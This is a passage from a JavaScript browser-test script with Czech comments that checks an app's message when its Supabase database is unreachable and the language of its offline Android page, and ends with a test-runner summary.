    // Uspaný projekt Supabase (23. 12. 2026) nemá ani adresu: jezdec se dozví, co s tím, a na práva z GDPR má e-mail
    await p2.unroute("https://*.supabase.co/**"); await p2.route("https://*.supabase.co/**", r => r.abort("namenotresolved"));
    await p2.locator("#md-get").click();
    await p2.waitForFunction(() => /neodpovídá.*e-mail/.test(document.getElementById("md-msg").textContent), null, { timeout: 5000 }).then(() => ok("uspaná databáze: stažení vlastních dat poradí e-mail", true), async () => ok("uspaná databáze: stažení vlastních dat poradí e-mail", false, await p2.locator("#md-msg").textContent()));
    await p2.close();
    // Obal pro Android bez sítě: jazyk telefonu, věty stejné jako v aplikaci
    const vet = {};
    for (const [locale, kod] of [["cs-CZ", "cs"], ["de-AT", "de"], ["no", "nb"], ["pt-PT", "pt-PT"], ["ja-JP", "en"]]) {
      const c = await browser.newContext({ locale }), p3 = await c.newPage(); await p3.goto(base + "nativni/www/bez-site.html");
      vet[kod] = await p3.evaluate(() => [document.documentElement.lang, document.querySelector("p").textContent, document.querySelector("a").textContent]); await c.close();
    }
    ok("Android bez sítě: stránka je v jazyce telefonu, jinak anglicky", Object.entries(vet).every(([k, v]) => v[0] === k), JSON.stringify(vet));
  } finally { await browser.close(); server.close(); }
}

(async () => {
  const t0 = Date.now();
  testPages(); testKeys();
  await testLibs(process.argv.includes("--osv"));
  testDatabase();
  await testBrowser();
  console.log("\nÚspěšných: " + passed + ", neúspěšných: " + failed + (skipped ? ", přeskočeno: " + skipped : ""));
  console.log("Doba běhu: " + ((Date.now() - t0) / 1000).toFixed(1).replace(".", ",") + " s");
  process.exit(failed ? 1 : 0);
})().catch(e => { console.log("✗ testy doběhly → " + (e && e.stack || e)); process.exit(1); });
